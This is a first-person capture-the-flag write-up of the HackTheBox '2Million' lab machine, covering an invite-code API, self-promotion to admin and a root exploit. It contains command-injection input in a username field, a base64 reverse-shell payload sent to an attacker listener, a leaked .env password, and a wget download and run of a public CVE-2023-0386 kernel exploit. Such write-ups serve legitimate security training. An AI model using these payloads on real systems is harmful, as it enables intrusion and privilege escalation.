# HackTheBox: 2Million Writeup

**Difficulty:** Easy \
**Machine IP:** 10.129.229.66

## 1. Recon

### Network Scanning

I started by connecting to the HTB VPN and scanned with nmap.

```bash
nmap -sS -sV 10.129.229.66

```

The scan showed me two open ports:

* 22/tcp (SSH): OpenSSH 8.9p1 Ubuntu 3ubuntu0.1
* 80/tcp (HTTP): nginx

I added the domain to my hosts file and visited the website.

### Web Reconnaissance

While visiting the site, I went to the login page but I didn't have any credentials so I couldn't login, so I decided to try and sign up. The registration page asked for an invite code, with a message telling me "feel free to hack in".

I decided to try and view the page source and discovered a JavaScript file related to invite codes. The code was obfuscated, so I used GPT-OSS:20b (a localhosted LLM model) to deobfuscate it and understand how it worked. The LLM revealed the `verifyInviteCode` and `makeInviteCode` functions, pointing to an API endpoint that stood out: `/api/v1/invite/how/to/generate`.

## 2. Initial Foothold

### Generating an Invite Code

I sent a POST request to the endpoint I found:

```bash
curl -X POST http://2million.htb/api/v1/invite/how/to/generate

```

The response contained a hint that was encrypted, I recognized the cipher used as ROT13, a variation of the caesar cipher. Decrypting it revealed a message:

> "In order to generate the invite code, make a POST request to /api/v1/invite/generate"

Following the hint, I sent a post request to the endpoint:

```bash
curl -X POST http://2million.htb/api/v1/invite/generate

```

This returned a base64 encoded string. Decoding it gave me a valid invite code:

```bash
echo "OFMzVE0tMVAxUDAtWVlSNkktVUc5RFE=" | base64 -d
# Result: 8S3TM-1P1P0-YYR6I-UG9DQ

```

### API Enumeration

With the invite code, I registered and logged in. I noticed a "Connection Pack" download button which triggered a GET request to `/api/v1/user/vpn/generate`.

I was curious about the overall API structure so I fuzzed `/api/v1` and found a list of endpoints, including endpoints intended for administrators.

* `GET /api/v1/admin/auth`
* `POST /api/v1/admin/vpn/generate`
* `PUT /api/v1/admin/settings/update`

## 3. Becoming an admin

### Bypassing Authorization

My first couple attempts to hit the located endpoints resulted in `401 Unauthorized`. I fixed this by including my `PHPSESSID` cookie in the `curl` requests.. a rookie mistake.

I targeted the settings update endpoint to see if I could update the user I created to an administrator. The API required the `Content-Type` to be `application/json` and asked for an `email` and an `is_admin` parameter.

After some trial and error, I successfully became an admin:

```bash
curl -X PUT http://2million.htb/api/v1/admin/settings/update \
--cookie "PHPSESSID=..." \
--header "Content-Type: application/json" \
--data '{"email":"a@a.com", "is_admin": 1}'

```

## 4. Exploitation

Now an admin, I returned to the `/api/v1/admin/vpn/generate` endpoint. The API asked for a `username` parameter. Seeing as this was an "easy" box, I wanted to check for something simple so I tested for command injection by adding `;whoami;` to my username parameter, which successfully returned `www-data`, confirming that we are able to inject commands and run code on the server.

### Reverse Shell

To obtain a shell, I set up a `nc` listener on my attackbox and I injected a base64 reverse shell payload to avoid any issues:

```bash
curl -X POST http://2million.htb/api/v1/admin/vpn/generate \
--cookie "PHPSESSID=..." \
--header "Content-Type: application/json" \
--data '{"username": "a;echo YmFzaCAtaSA+Ji... | base64 -d | bash;"}'

```

## 5. Privilege Escalation (System)

### Lateral Movement

As www-data, I listed the directory contents using `ls -la` and found a .env file containing credentials:

* DB_USERNAME: `admin`
* DB_PASSWORD: `SuperDuperPass123`

I used these credentials to SSH into the box as the `admin` user and grabbed the user flag.

### Kernel Exploitation (CVE-2023-0386)

Checking the admin's mail showed me a warning about a serious "OverlayFS / FUSE" vulnerability.

I looked online for recent OverlayFS vulnerabilities matching the description and found CVE-2023-0386. After some searching, I found a working PoC on GitHub.

I downloaded the exploit zip from [this GitHub repository](https://github.com/sxlmnwb/CVE-2023-0386), transferred it to the server using a Python HTTP server, and ran it:

```bash
# On target machine
wget http://10.10.15.45:8080/cve.zip
unzip cve.zip
cd CVE-2023-0386
./fuse ./ovlcap/lower ./gc &
./exp

```

The exploit succeeded, I had a root shell. I went to `/root` and captured the final flag, completing the box.

Overall, a fun challenge that wasn't too difficult.
